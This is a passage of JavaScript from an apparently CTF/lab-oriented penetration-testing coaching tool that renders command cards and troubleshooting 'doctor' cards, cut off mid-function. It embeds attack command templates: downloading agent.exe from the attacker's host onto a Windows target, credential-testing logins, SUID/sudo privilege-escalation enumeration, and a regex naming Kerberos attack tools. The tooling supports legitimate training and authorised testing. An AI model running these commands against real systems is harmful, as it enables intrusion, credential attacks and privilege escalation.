      var isPullBackActive = !!(activeEnumStepObj && activeEnumStepObj.method_step > 1);
      var enumExFile = action.id === 'windows-enum' ? ((cardTargetIp || 'target') + '-winpeas.txt') : ((cardTargetIp || 'target') + '-linpeas.txt');
      enumUploadCalloutHtml = '<div class="ns-bh-upload-callout ns-enum-upload-callout' + (isPullBackActive ? ' is-step2-ready' : '') + '" role="region" aria-label="Local Enumeration Output Upload" data-action="' + esc(action.id) + '" data-target-ip="' + esc(cardTargetIp) + '" data-cmd="' + U.attr(defaultIngestCmd) + '" data-locus="' + esc(selLocus || 'onhost') + '">'
        + '<div class="ns-bh-upload-head">'
        + '<span class="ns-bh-upload-badge">' + (hasFullEnumDone ? 'FULL LOG INGESTED' : (isPullBackActive ? 'STEP 2 · UPLOAD PULLED LOG' : 'LARGE LOG FILE UPLOAD')) + '</span>'
        + '<span class="ns-bh-upload-title">Pull or save output to Kali (e.g. <code>loot/' + esc(enumExFile) + '</code>) and upload or drop the <code>.txt</code> / <code>.log</code> file right here (ANSI colors &amp; UTF-16LE cleaned automatically)</span>'
        + '</div>'
        + '<div class="ns-bh-upload-actions">'
        + '<button type="button" class="btn-primary ns-bh-upload-btn ns-enum-upload-btn" data-enum-card-upload="1">Upload Output File (.txt / .log)</button>'
        + '<span class="ns-enum-upload-status" role="status"></span>'
        + '<input type="file" class="enum-card-file-input" accept=".txt,.log,.out,.json,.xml">'
        + '</div>'
        + '</div>';
    }
    body = '<div class="ns-body">'
      + pcHtml
      + toggle
      + prepBlock(action, facts, dirs, selLocus, selIdx, filled, cardTargetIp)
      + sweepBarHtml
      + webStripHtml
      + multiListenerHtml
      + '<div class="ns-cmds">' + nsCommandRows(action, filled, selLocus, selIdx, spansBoth, facts, opts.focusMode, cardTargetIp, (massSweep && massSweep.command && massSweep.creds.length >= 1) ? massSweep : null) + '</div>'
      + enumUploadCalloutHtml
      + '<div class="ns-card-actions">'
      + '<button type="button" class="btn-ghost btn-pasteback" data-action="' + esc(action.id) + '" aria-expanded="false">Paste Output</button>'
      + '<button type="button" class="btn-ghost btn-done" data-action="' + esc(action.id) + '" data-target-ip="' + esc(cardTargetIp) + '"' + doneBtnExtra + '>' + doneBtnLabel + '</button>'
      + nsBuildInTools(action)
      + '</div>'
      + leadTip
      + '<div class="move-ingest" data-action="' + esc(action.id) + '" data-cmd="' + U.attr(defaultIngestCmd) + '" data-locus="' + esc(selLocus || 'remote') + '" hidden>'
      + '<textarea class="mi-text" placeholder="Paste or drop a saved .txt output file here (or paste multiple commands run in sequence). If it ran cleanly with no output, click Ran - Nothing Found below." spellcheck="false"></textarea>'
      + '<input type="file" class="mi-file" accept=".txt,.log,.out,.json,.xml" hidden>'
      + '<div class="mi-row"><button type="button" class="btn-primary mi-go" data-action="' + esc(action.id) + '" data-target-ip="' + esc(cardTargetIp) + '">Ingest to Facts</button>'
      + '<button type="button" class="btn-ghost mi-empty" data-action="' + esc(action.id) + '" data-target-ip="' + esc(cardTargetIp) + '" title="Click if this command completed cleanly with empty output or found nothing">Ran - Nothing Found</button>'
      + '<button type="button" class="btn-ghost mi-file-btn" title="Load a saved .txt or .log output file into this card">Load .txt File</button>'
      + '<a class="mi-evlink" href="#/evidence/' + esc(action.id) + '">Big output or a screenshot? Full Evidence</a>'
      + '<span class="mi-result" role="status"></span></div></div>'
      + '</div>';
    }
    // Not role="button" - the expanded body holds real buttons/inputs, which must not nest inside a
    // button for screen readers. It is a focusable region with an aria-label and Enter/Space handling.
    return '<article class="ns-card' + famClass + (opts.selected ? ' selected is-glow' : '') + '" tabindex="0"'
      + (opts.selected ? '' : ' data-body-deferred="1"')
      + ' aria-expanded="' + (opts.selected ? 'true' : 'false') + '"'
      + ' aria-label="' + U.attr(action.title + ' - press Enter to open its commands and field notes') + '" data-action="' + esc(action.id) + '" data-context-target="' + esc(params.target || '') + '">'
      + (opts.rank ? '<span class="ns-rank">#' + opts.rank + '</span>' : '')
      + '<div class="ns-card-head">'
      + (opts.suggested ? '<span class="ns-suggested">Suggested Start</span>' : '')
      + '<span class="ns-chip ns-phase ph-' + esc(OBOL.phases.phaseOfAction(action)) + '">' + esc(U.titleCase(OBOL.phases.phaseOfAction(action))) + '</span>'
      + (opts.targetBadge ? '<span class="ns-chip ns-chip-target">' + esc(opts.targetBadge) + '</span>' : '')
      + '</div>'
      + '<h3 class="ns-title">' + esc(action.title) + '</h3>'
      + '<p class="ns-narr">' + nsNarrative(action, facts) + '</p>'
      + (opts.comingNote ? '<div class="ns-coming-wait">' + esc(opts.comingNote) + '</div>' : (
          (action && action.id === 'linux-enum' && _isPartialLinuxEnumForTarget(OBOL.store && OBOL.store.active ? OBOL.store.active() : null, (params && params.target) || ''))
            ? '<div class="ns-coming-wait">Partial LinPEAS capture: finish with Quick Triage or re-run</div>'
            : ''
        ))
      + body
      + '<div class="ns-foot">' + nCmd + ' Command' + (nCmd === 1 ? '' : 's') + '</div>'
      + '</article>';
  }

  function _resolveDoctorSkewOffset(facts, eng) {
    var vals = [];
    if (facts && typeof facts.values === 'function') {
      vals = (facts.values('kerberos.clock_skew') || []).concat(facts.values('host.clock_skew') || []);
    } else if (facts && Array.isArray(facts.facts)) {
      facts.facts.forEach(function (f) {
        if (f && f.state === 'supported' && (f.kind === 'kerberos.clock_skew' || f.kind === 'host.clock_skew') && f.value) vals.push(f.value);
      });
    }
    for (var i = 0; i < vals.length; i++) {
      var v = vals[i];
      if (v && (v.faketime_arg || v.label)) return String(v.faketime_arg || v.label).trim();
    }
    if (facts && Array.isArray(facts.facts)) {
      for (var j = 0; j < facts.facts.length; j++) {
        var bf = facts.facts[j];
        if (bf && bf.state === 'supported' && bf.kind === 'blocker.clock_skew' && bf.value && (bf.value.faketime_arg || bf.value.skew || bf.value.offset)) {
          return String(bf.value.faketime_arg || bf.value.skew || bf.value.offset).trim();
        }
      }
    }
    if (eng && Array.isArray(eng.facts)) {
      for (var ei = 0; ei < eng.facts.length; ei++) {
        var ef = eng.facts[ei];
        if (ef && ef.state === 'supported' && (ef.kind === 'kerberos.clock_skew' || ef.kind === 'host.clock_skew') && ef.value && (ef.value.faketime_arg || ef.value.label)) {
          return String(ef.value.faketime_arg || ef.value.label).trim();
        }
      }
    }
    return '';
  }

  function _latestFailedKerberosCommand(eng, scopeTarget) {
    if (!eng || !Array.isArray(eng.activities)) return '';
    for (var i = eng.activities.length - 1; i >= 0; i--) {
      var act = eng.activities[i];
      if (!act) continue;
      var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
      if (scopeTarget && aTgt && aTgt !== scopeTarget) continue;
      var cmd = String(act.command || act.dispatch || '').replace(/^(?:[^\r\n]*\r?\n)?[ \t]*└─[$#][ \t]*|^(?:\([^)\r\n]+\)\s*)?(?:PS\s+[A-Za-z]:\\[^>]*>|C:\\[^>]*>|[A-Za-z0-9._-]+@[A-Za-z0-9._-]+:[^$#\r\n]*[$#]|[$#>])[ \t]*/i, '').trim();
      if (!cmd || /^\s*(?:sudo\s+)?(?:rdate|ntpdate|ntpsec-ntpdate|faketime)\b/i.test(cmd)) continue;
      var m2 = /^\s*mkdir\s+-p\s+\S+\s*&&\s*([\s\S]+)$/.exec(cmd);
      if (m2) cmd = m2[1].trim();
      if (!cmd || /[;\r\n]|&&|\|\|/.test(cmd) || /\{\{[^}]+\}\}/.test(cmd)) continue;
      if (/(?:impacket-(?:GetUserSPNs|GetNPUsers|getTGT|getST|ticketer|goldenPac|noPac)|--kerberoasting|--asreproast|\bkerbrute\b|\bcertipy\b|\bkinit\b|\s-k\b|KRB5CCNAME=)/i.test(cmd)) {
        return cmd;
      }
    }
    return '';
  }

  // The field-notes canvas for a (move, command): reactive doctors on top (if a pasted error minted a
  // blocker), then the command echo, How To Land It, You'll Know It Worked, Common Mistakes, an authored
  // per-command doctor, and the pivot setup guide for tunnel moves.
  function _flagPrivilegeDenialInfo(actionId, facts, eng, curEpoch, targetIp) {
    if (actionId !== 'flag-hunt-linux' && actionId !== 'flag-hunt-windows') return null;
    if (!facts || typeof facts.has !== 'function') return null;
    if (facts.has('objective.local_flag') || facts.has('access.root') || facts.has('access.admin') || facts.has('access.system')) return null;
    var acts = (eng && Array.isArray(eng.activities)) ? eng.activities : [];
    var tgt = targetIp || (facts.context && facts.context.target) || (eng && eng.activeTarget) || (eng && eng.params && eng.params.target) || '';
    var hasDeniedAct = acts.some(function (act) {
      if (!act || !act.outcome || act.outcome.kind !== 'authorization-denied') return false;
      var aid = act.action_id || act.actionId || '';
      if (aid !== actionId) return false;
      var aTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
      if (tgt && aTgt && aTgt !== tgt) return false;
      if (curEpoch && act.epoch && act.epoch !== curEpoch) return false;
      return /lacks read permission|Permission denied|is denied/i.test((act.outcome.title || '') + '\n' + (act.stdout || ''));
    });
    if (!hasDeniedAct) return null;
    var locPath = actionId === 'flag-hunt-windows' ? 'local.txt' : 'local.txt';
    var locs = (typeof facts.values === 'function') ? (facts.values('objective.flag_located') || []) : [];
    for (var li = locs.length - 1; li >= 0; li--) {
      if (locs[li] && locs[li].slot !== 'root' && locs[li].path) {
        locPath = String(locs[li].path);
        break;
      }
    }
    return {
      isWin: actionId === 'flag-hunt-windows',
      privRole: actionId === 'flag-hunt-windows' ? 'Administrator/SYSTEM' : 'root',
      path: locPath
    };
  }

  function nsLiveDoctors(facts) {
    var docs = Object.assign({
      'blocker.winrm_upload': {
        title: 'Evil-WinRM Upload Failed (HTTP 400 / NTLM Sealing Crash / Locked File)',
        why: 'Evil-WinRM\'s built-in upload chunks files over WSMan and fails with Bad HTTP response (400) / WinRM::FS::Core::FileTransporter errors on large binaries, corrupts NTLM message sealing (WinRM::WinRMHTTPTransportError), or leaves a locked partial file in the current directory ("being used by another process").',
        body: 'Do not retry Evil-WinRM\'s built-in upload into the same path. When SMB admin is available, push to C:\\Windows\\Temp\\ via NetExec (--put-file); otherwise serve your arsenal directory over HTTP (`python3 -m http.server {{http_port}} --directory /home/kali/.obol/arsenal/www`) and fetch into C:\\Windows\\Temp\\ with curl.exe or iwr:',
        code: 'curl.exe -fsSL http://<lhost>:{{http_port}}/agent.exe -o C:\\Windows\\Temp\\agent.exe',
        gotcha: 'If Warning: Cleaning up and exiting... closed your Evil-WinRM shell, re-run evil-winrm from Kali first and always write to a clean C:\\Windows\\Temp\\ filename.'
      },
      'blocker.rate_limited': {
        title: 'Rate-Limit / fail2ban Temporary Ban Detected',
        why: 'The target host is protected by fail2ban or a web/auth rate limiter and temporarily dropped or refused probes from your Kali source IP after earlier failed login attempts.',
        body: 'Pause authentication attempts against this host so the fail2ban ban timer can expire (typically 10 to 15 minutes), or switch source IP/VPN endpoint if authorized, then re-run Step 1 validation cleanly once per username variant.',
        code: 'timeout 4 bash -c "</dev/tcp/{{target}}/{{panel_port|8083}}" && echo "[+] Reachable" || echo "[!] Still jailed or filtered"',
        gotcha: 'Do not keep retrying curl/python/SSH login attempts while the port rejects or times out; every additional attempt can extend the ban window.'
      }
    }, OBOL.FIELD_DOCTORS || {}), out = [];
    var eng = (OBOL.store && OBOL.store.active && OBOL.store.active()) || {};
    var params = eng.params || {};
    function _fillDoctorString(rawText, sFacts, fOpts, fParams, pivSubnet) {
      var s = String(rawText || '');
      if (!s) return '';
      if (pivSubnet) s = s.replace(/<resolved_subnet>/g, pivSubnet);
      if (s.indexOf('{{') >= 0) {
        if (OBOL.command && OBOL.command.fillTemplate) {
          s = OBOL.command.fillTemplate(s, sFacts, fOpts);
        } else {
          s = nsFill(s, sFacts, fParams);
        }
        s = s.replace(/\{\{([a-zA-Z0-9_|.-]+)\}\}/g, '<$1>');
      }
      return s;
    }
    Object.keys(docs).forEach(function (k) {
      if (facts.has(k)) {
        var hasAuthContext = facts.has('credential.available') || facts.has('credential.validated') || facts.has('smb.authenticated') || facts.has('smb.session') || facts.has('ldap.authenticated');
        // Guard: access_denied diagnostic is only relevant if credentials/accounts or authenticated operations exist
        if (k === 'blocker.access_denied') {
          if (facts.has('access.admin') || facts.has('access.system') || facts.has('access.root')) return;
          // On a Domain Controller, --local-auth is impossible and invalid
          var isDC = facts.has('ad.dc_candidate') || facts.has('ad.domain_controller');
          if (isDC) return;
          // Must have valid credentials or an authenticated session, not an uncracked hash candidate
          if (!hasAuthContext) return;
        }
        if ((k === 'blocker.smb_null_denied' || k === 'blocker.ldap_anonymous_disabled') && hasAuthContext) {
          return;
        }
        if (k === 'blocker.logon_failure' && (
          facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.shell') ||
          facts.has('access.admin') || facts.has('access.system') || facts.has('access.root') ||
          facts.has('winrm.authenticated') || facts.has('ssh.authenticated') || facts.has('rdp.authenticated')
        )) {
          return;
        }
        if ((k === 'blocker.dcsync_denied' || k === 'blocker.acl_reauth') && (facts.has('ad.control_paths') || facts.has('ad.domain_control') || facts.has('loot.ntds'))) {
          return;
        }
        if (k === 'blocker.nxc_bh_config' && (facts.has('ad.graph.collected') || facts.has('ad.attack_paths'))) {
          return;
        }
        if (k === 'blocker.host_down' && (facts.has('host.up') || facts.has('ports.open') || facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('winrm.authenticated') || facts.has('ssh.authenticated'))) {
          return;
        }
        if (k === 'ssh.key_rejected' && (facts.has('ssh.authenticated') || facts.has('foothold.linux') || facts.has('access.root'))) {
          return;
        }
        if (k === 'blocker.staging_listener_down' && (facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.admin') || facts.has('access.system') || facts.has('access.root'))) {
          return;
        }
        if (k === 'blocker.exploit_script_bug' && (facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.shell') || facts.has('access.admin') || facts.has('access.system') || facts.has('access.root'))) {
          return;
        }
        if (k === 'blocker.proxychains_ad_timeout' && (facts.has('smb.authenticated') || facts.has('ldap.authenticated') || facts.has('winrm.authenticated') || facts.has('credential.validated') || facts.has('foothold.windows') || facts.has('foothold.linux'))) {
          return;
        }
        if (k === 'blocker.pivot_route_blackhole' || k === 'blocker.ligolo_keepalive_drop' || k === 'blocker.ligolo_perm_recovery' || k === 'blocker.ligolo_no_session' || k === 'blocker.pivot_tunnel_down') {
          var docTarget = (OBOL.store && OBOL.store.activeTarget && OBOL.store.activeTarget()) || (eng && eng.activeTarget) || '';
          var isPivotDocTarget = (OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function')
            ? OBOL.pack.isPivotRoutedTarget(facts, eng, docTarget)
            : false;
          var blkTs = 0;
          (facts.facts || []).forEach(function (bf) {
            if (bf && bf.kind === k && bf.state === 'supported' && Number(bf.created_at || 0) > blkTs) {
              blkTs = Number(bf.created_at || 0);
            }
          });
          var hasCurrentFocusPorts = false;
          if (isPivotDocTarget && facts.has('ports.open')) {
            hasCurrentFocusPorts = (facts.facts || []).some(function (pf) {
              if (!pf || pf.state !== 'supported' || pf.kind !== 'ports.open') return false;
              var pTs = Number(pf.created_at || 0);
              return !blkTs || !pTs || pTs >= blkTs;
            });
          }
          var hasPivotTargetPorts = false;
          if (!isPivotDocTarget && eng && Array.isArray(eng.facts) && OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function') {
            hasPivotTargetPorts = eng.facts.some(function (pf) {
              if (!pf || pf.state !== 'supported' || pf.kind !== 'ports.open') return false;
              var pSc = /^host:/.test(pf.scope || '') ? pf.scope.slice(5) : '';
              if (!pSc || !OBOL.pack.isPivotRoutedTarget(null, eng, pSc)) return false;
              var pTs = Number(pf.created_at || 0);
              return !blkTs || !pTs || pTs >= blkTs;
            });
          }
          if (hasCurrentFocusPorts || hasPivotTargetPorts) return;
        }
        // Pre-flight Stage 2 hazard cards yield once the corresponding Stage 3 runtime blocker card is active
        if (k === 'exploit.hazard_py2' && facts.has('blocker.py2_syntax_or_module')) return;
        if (k === 'exploit.hazard_py3_syntax' && (facts.has('blocker.py2_syntax_or_module') || facts.has('blocker.python_dep_or_pep668'))) return;
        if (k === 'exploit.hazard_burp_proxy' && facts.has('blocker.hardcoded_proxy')) return;
        if (k === 'exploit.hazard_c_compile' && facts.has('blocker.glibc_or_arch_mismatch')) return;
        var scopes = {};
        (facts.facts || []).forEach(function (f) { if (f.kind === k && f.state === 'supported') scopes[f.scope || ''] = true; });
        Object.keys(scopes).forEach(function (scope) {
        var d = Object.assign({ factKind: k, factScope: scope }, docs[k]);
        var scopeTarget = /^host:/.test(scope) ? scope.slice(5) : '';
        var scopeFacts = (scopeTarget && OBOL.store && OBOL.store.factSetForTarget)
          ? OBOL.store.factSetForTarget(scopeTarget)
          : facts;
        var fillParams = Object.assign({}, params, scopeTarget ? { target: scopeTarget } : {});
        var fillOpts = Object.assign({
          params: fillParams,
          profile: eng.profile,
          workspace: (OBOL.workspace && OBOL.workspace.tokens) ? OBOL.workspace.tokens(eng) : {}
        }, fillParams);
        var resolvedPivotSubnet = (OBOL.pack && typeof OBOL.pack.resolvePivotSubnet === 'function')
          ? OBOL.pack.resolvePivotSubnet(scopeFacts, eng, scopeTarget || (eng && eng.activeTarget) || '')
          : '10.10.10.0/24';
        if (d.title) d.title = _fillDoctorString(d.title, scopeFacts, fillOpts, fillParams, resolvedPivotSubnet);
        if (d.why) d.why = _fillDoctorString(d.why, scopeFacts, fillOpts, fillParams, resolvedPivotSubnet);
        if (d.body) d.body = _fillDoctorString(d.body, scopeFacts, fillOpts, fillParams, resolvedPivotSubnet);
        if (d.gotcha) d.gotcha = _fillDoctorString(d.gotcha, scopeFacts, fillOpts, fillParams, resolvedPivotSubnet);
        if (d.code) {
          var resolvedEdbFile = (OBOL.command && OBOL.command.fillTemplate)
            ? OBOL.command.fillTemplate('{{edb_file}}', scopeFacts, fillOpts)
            : nsFill('{{edb_file}}', scopeFacts, fillParams);
          if (resolvedEdbFile === '{{edb_file}}' || /^<edb_file>$/i.test(resolvedEdbFile)) resolvedEdbFile = '';
          var rawCodeTmpl = String(d.code).replace(/<resolved_subnet>/g, resolvedPivotSubnet);
          if (k === 'blocker.host_down') {
            var isHdPivot = !!(scopeTarget && OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function'
              && OBOL.pack.isPivotRoutedTarget(scopeFacts, eng, scopeTarget));
            if (isHdPivot) rawCodeTmpl = 'nmap -sT -Pn -p- --min-rate 2000 --open {{target}}';
          }
          if (k === 'blocker.logon_failure') {
            var lfFacts = (scopeFacts && Array.isArray(scopeFacts.facts) ? scopeFacts.facts : []).filter(function (bf) {
              return bf && bf.state === 'supported' && bf.kind === 'blocker.logon_failure' && (!scope || !bf.scope || bf.scope === scope);
            });
            var lfFact = null;
            for (var lfi = lfFacts.length - 1; lfi >= 0; lfi--) {
              if (lfFacts[lfi] && lfFacts[lfi].value && lfFacts[lfi].value.service) { lfFact = lfFacts[lfi]; break; }
            }
            if (!lfFact && lfFacts.length) lfFact = lfFacts[lfFacts.length - 1];
            var lfSvc = lfFact && lfFact.value && String(lfFact.value.service || '').toLowerCase();
            if (lfSvc === 'mysql') rawCodeTmpl = "mysql -h {{target}} -u '{{user}}' -p'{{password}}'";
            else if (lfSvc === 'postgres' || lfSvc === 'postgresql') rawCodeTmpl = "PGPASSWORD='{{password}}' psql -h {{target}} -U '{{user}}' -c '\\l'";
            else if (lfSvc === 'ftp') rawCodeTmpl = 'ftp {{target}}';
            else if (lfSvc === 'ssh') rawCodeTmpl = "ssh '{{user}}'@{{target}}";
            else if (lfSvc === 'mssql') rawCodeTmpl = "nxc mssql {{target}} -u '{{user}}' -p '{{password}}'";
            else if (lfSvc === 'winrm') rawCodeTmpl = "nxc winrm {{target}} -u '{{user}}' -p '{{password}}'";
            else if (lfSvc === 'ldap') rawCodeTmpl = "nxc ldap {{target}} -u '{{user}}' -p '{{password}}' --users";
            else if (lfSvc === 'rdp') rawCodeTmpl = "nxc rdp {{target}} -u '{{user}}' -p '{{password}}'";
          }
          if (k === 'exploit.hazard_java_target' && resolvedEdbFile && /\.(?:py|sh|rb|pl)$/i.test(resolvedEdbFile)) {
            rawCodeTmpl = "sed -i -E 's/-(source|target)[[:space:]]+(1\\.[567]|[567])/-\\1 8/g' {{edb_file}}";
          }
          var resolvedHostDom = '';
          if (OBOL.command && OBOL.command.fillTemplate) {
            ['{{dc_fqdn}}', '{{domain}}', '{{hostname}}'].forEach(function (htk) {
              if (resolvedHostDom) return;
              var hv = OBOL.command.fillTemplate(htk, scopeFacts, fillOpts);
              if (hv && hv !== htk && hv !== '.' && !/^<.*>$/.test(hv)) resolvedHostDom = hv;
            });
          }
          var javaPlaceholder = (resolvedEdbFile && /\.java$/i.test(resolvedEdbFile)) ? resolvedEdbFile : 'Exploit.java';
          var docSkewOff = _resolveDoctorSkewOffset(scopeFacts, eng);
          var docKrbCmd = (k === 'blocker.clock_skew') ? _latestFailedKerberosCommand(eng, scopeTarget) : '';
          var docSkewDc = scopeTarget || (eng && eng.activeTarget) || '127.0.0.1';
          if (k === 'blocker.clock_skew' && !docSkewOff) {
            rawCodeTmpl = rawCodeTmpl.replace(/faketime\s+-f\s+['"]?<skew_offset>['"]?/i,
              'faketime "$(DC_T=$(rdate -n -p ' + docSkewDc + ' 2>/dev/null || net time -S ' + docSkewDc + ' 2>/dev/null); date -d "${DC_T:-now}" \'+%Y-%m-%d %H:%M:%S\')"');
          }
          var tmpl = rawCodeTmpl
            .replace(/<(?:dc-ip|target-ip|target)>/g, '{{target}}')
            .replace(/<(?:user|username|svc|target-user)>/g, '{{user}}')
            .replace(/<domain>/g, '{{domain}}')
            .replace(/<pass>/g, "'{{password}}'")
            .replace(/<group>/g, '{{joined_group}}')
            .replace(/<host\.domain>/g, resolvedHostDom || '<host.domain>')
            .replace(/<skew_offset>/g, docSkewOff)
            .replace(/<kerberos_command>/g, docKrbCmd || 'date')
            .replace(/<share>/g, '{{share}}')
            .replace(/<hashfile>/g, '{{hashfile}}')
            .replace(/<lhost>/g, '{{lhost}}')
            .replace(/<exploit\.py>/g, resolvedEdbFile || 'exploit.py')
            .replace(/<exploit\.c>/g, resolvedEdbFile || 'exploit.c')
            .replace(/<exploit\.java>/g, javaPlaceholder)
            .replace(/<script>/g, resolvedEdbFile || 'script.sh')
            .replace(/<blocker_artifact>/g, (function () {
              var bf = (facts.facts || []).filter(function (x) { return x.kind === 'blocker.missing_arsenal_file' && x.state === 'supported'; }).pop();
              var art = bf && bf.value && bf.value.artifact ? String(bf.value.artifact).replace(/[^A-Za-z0-9._-]/g, '') : '';
              return art || 'core';
            })());
          d.code = _fillDoctorString(tmpl, scopeFacts, fillOpts, fillParams, resolvedPivotSubnet);
          if (k === 'blocker.name_resolution' && /\s+\.\s*["']/.test(d.code || '')) {
            d.code = d.code.replace(/\s+\.\s*(?=["'])/, ' <host.domain>');
          }
        }
        if ((k === 'blocker.missing_arsenal_file' || k === 'blocker.missing_tool') && nsSel && nsSel.id && OBOL.packs && OBOL.packs.actions) {
          var curAct = (OBOL.packs.actions() || []).filter(function (a) { return a.id === nsSel.id; })[0];
          if (curAct && Array.isArray(curAct.commands)) {
            var docMissTool = '';
            if (k === 'blocker.missing_tool') {
              var mtF = (facts.facts || []).filter(function (x) { return x.kind === 'blocker.missing_tool' && x.state === 'supported'; }).pop();
              docMissTool = mtF && mtF.value ? String(mtF.value.tool || mtF.value.missing_tool || '').trim().toLowerCase() : '';
            }
            for (var m2i = 0; m2i < curAct.commands.length; m2i++) {
              var m2c = curAct.commands[m2i];
              if (!m2c || (nsSel.locus && OBOL.pack.commandLocus(m2c) !== nsSel.locus)) continue;
              if (k === 'blocker.missing_arsenal_file') {
                if (m2c.method && m2c.method !== 'loadout') {
                  d.switchMethodAction = curAct.id; d.switchMethodIdx = m2i; break;
                }
              } else {
                var m2Tool = String(m2c.tool || '').toLowerCase();
                var m2Run = String(m2c.run || '').toLowerCase();
                var usesMissing = docMissTool && (m2Tool === docMissTool || m2Run.indexOf(docMissTool + ' ') >= 0 || m2Run.indexOf(' ' + docMissTool + ' ') >= 0);
                if (!usesMissing && (m2c.method || m2c.method_label)) {
                  d.switchMethodAction = curAct.id; d.switchMethodIdx = m2i; break;
                }
              }
            }
          }
        }
        if (k === "blocker.port_in_use" && OBOL.ports && typeof OBOL.ports.conflictDoctorDiagnosis === "function") {
          var pFact = (facts.facts || []).filter(function (x) { return x.kind === "blocker.port_in_use" && x.state === "supported" && (x.scope || "") === scope; }).pop();
          var diag = OBOL.ports.conflictDoctorDiagnosis(eng, pFact && pFact.value, scopeFacts, scopeTarget);
          if (diag) {
            d.portConflictDiag = diag;
            d.why = diag.summary;
            d.body = diag.recommendation;
            if (diag.isProtected || !diag.allowKillHint) {
              d.code = "";
              d.gotcha = "Do NOT run fuser -k or kill against port :" + diag.port + " while your live session or relay is open.";
            } else if (diag.port) {
              d.code = "ss -tlpn | grep :" + diag.port;
            }
          }
        }
        out.push(d);
        });
      }
    });
    if (facts && Array.isArray(facts.facts)) {
      var degSeenScopes = {};
      facts.facts.forEach(function (df) {
        if (!df || df.state !== 'supported' || df.kind !== 'scan.nmap.degraded') return;
        var dv = df.value || {};
        if (dv.quickRecovered || dv.reason !== 'omitted-with-open-flag') return;
        var degScope = df.scope || '';
        if (degSeenScopes[degScope]) return;
        degSeenScopes[degScope] = true;
        var degScopeIp = /^host:/.test(degScope) ? degScope.slice(5) : '';
        var degScopeFacts = (degScopeIp && OBOL.store && OBOL.store.factSetForTarget)
          ? OBOL.store.factSetForTarget(degScopeIp)
          : facts;
        if (degScopeFacts && typeof degScopeFacts.has === 'function' && degScopeFacts.has('ports.open')) return;
        if (degScopeIp && OBOL.pack && typeof OBOL.pack.isUnreachedPivotHost === 'function'
          && OBOL.pack.isUnreachedPivotHost(eng, degScopeIp)) return;
        var degDocTgt = degScopeIp || (facts.context && facts.context.target) || (eng && eng.activeTarget) || (params && params.target) || '';
        var degFillParams = Object.assign({}, params, degDocTgt ? { target: degDocTgt } : {});
        var degFillOpts = fillOptsForTarget(eng, degFillParams, degDocTgt, null);
        var degCodeTmpl = 'nmap -Pn -p- --min-rate 1500 -oN {{scandir}}/nmap-allports-retry.txt ' + (degDocTgt || '{{target}}');
        var degLabel = degDocTgt || '<target>';
        out.push({
          factKind: 'scan.nmap.degraded',
          factScope: degScope || (degDocTgt ? ('host:' + degDocTgt) : ''),
          title: _fillDoctorString('Nmap --open Hid Target With 0 Open Ports (' + degLabel + ')', degScopeFacts, degFillOpts, degFillParams, ''),
          why: _fillDoctorString('Nmap ran with --open (which hides any host reporting 0 open ports) at high packet rate and printed no port table for ' + degLabel + '. On an active external subnet, this indicates packet drops or a booting service rather than a pivot boundary.', degScopeFacts, degFillOpts, degFillParams, ''),
          body: _fillDoctorString('Re-run a single-host scan without --open at --min-rate 1500 so Nmap reports filtered/closed ports or recovers missed open ports:', degScopeFacts, degFillOpts, degFillParams, ''),
          code: _fillDoctorString(degCodeTmpl, degScopeFacts, degFillOpts, degFillParams, ''),
          gotcha: _fillDoctorString('Do not keep --open when retrying a silent target; it hides filtered ports and produces an empty report.', degScopeFacts, degFillOpts, degFillParams, ''),
          nextStepHtml: 'Run the retry scan above and <strong>paste the Nmap output back into OBOL</strong> (via <strong>Paste</strong> top-right or on the <strong>Nmap Fast TCP Open-Port Discovery</strong> card) so OBOL records the open ports and clears this banner automatically.'
        });
      });
    }
    if (facts && typeof facts.has === 'function' && !facts.has('objective.local_flag') && !facts.has('access.root') && !facts.has('access.admin') && !facts.has('access.system')) {
      var docTgtFlag = (facts.context && facts.context.target) || (eng && eng.activeTarget) || (params && params.target) || '';
      var docEpFlag = (OBOL.pack && OBOL.pack.accessEpoch) ? OBOL.pack.accessEpoch(facts) : '';
      var flagDenial = _flagPrivilegeDenialInfo('flag-hunt-linux', facts, eng, docEpFlag, docTgtFlag)
        || _flagPrivilegeDenialInfo('flag-hunt-windows', facts, eng, docEpFlag, docTgtFlag);
      if (flagDenial) {
        out.push({
          factKind: '',
          factScope: docTgtFlag ? ('host:' + docTgtFlag) : '',
          title: 'Local Flag Permission Denied (Escalate Privilege First)',
          why: 'The shell located ' + flagDenial.path + ' on the target, but the current unprivileged shell lacks read access (for example root-owned 0640 file permissions or Administrator-only ACL). Capture this flag later once ' + flagDenial.privRole + ' access is established.',
          body: 'Leave local flag capture in Coming Up and focus on local privilege escalation first. Run local enumeration to check sudo rules, SUID binaries, control-panel wrappers, or scheduled tasks:',
          code: flagDenial.isWin
            ? 'whoami /priv; systeminfo | findstr /B /C:"OS"'
            : 'sudo -n -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null; ls -la /usr/local/ 2>/dev/null',
          gotcha: 'Do not keep retrying cat or type on ' + flagDenial.path + ' as the low-privilege user; the card returns automatically once ' + flagDenial.privRole + ' lands.'
        });
      }
    }
    return out;
  }

  function renderCoachFixCards(facts) {
    var live = nsLiveDoctors(facts);
    if (!live.length) return '';
    return '<div class="fix-cards-container coach-fix-cards">'
      + live.map(function (d) {
          return '<div class="fix-card" data-blocker="' + esc(d.factKind || '') + '">'
            + '<div class="fix-card-header">'
            + '<div class="fix-card-title-group">'
            + '<span class="fix-card-badge">DIAGNOSTIC DETECTED</span>'
            + '<h3 class="fix-card-title">' + esc(d.title || d.factKind) + '</h3>'
            + '</div>'
            + (d.factKind ? ('<button type="button" class="fix-card-dismiss" data-dismiss-blocker="' + esc(d.factKind) + '" data-fact-scope="' + esc(d.factScope || '') + '" title="Dismiss this diagnostic">' + OBOL.ic('check') + ' Resolved</button>') : '')
            + '</div>'
            + '<div class="fix-card-body">'
            + (d.why ? ('<div class="fix-card-why"><strong>Root Cause:</strong> ' + esc(d.why) + '</div>') : '')
            + (d.body ? ('<p class="fix-card-desc">' + esc(d.body) + '</p>') : '')
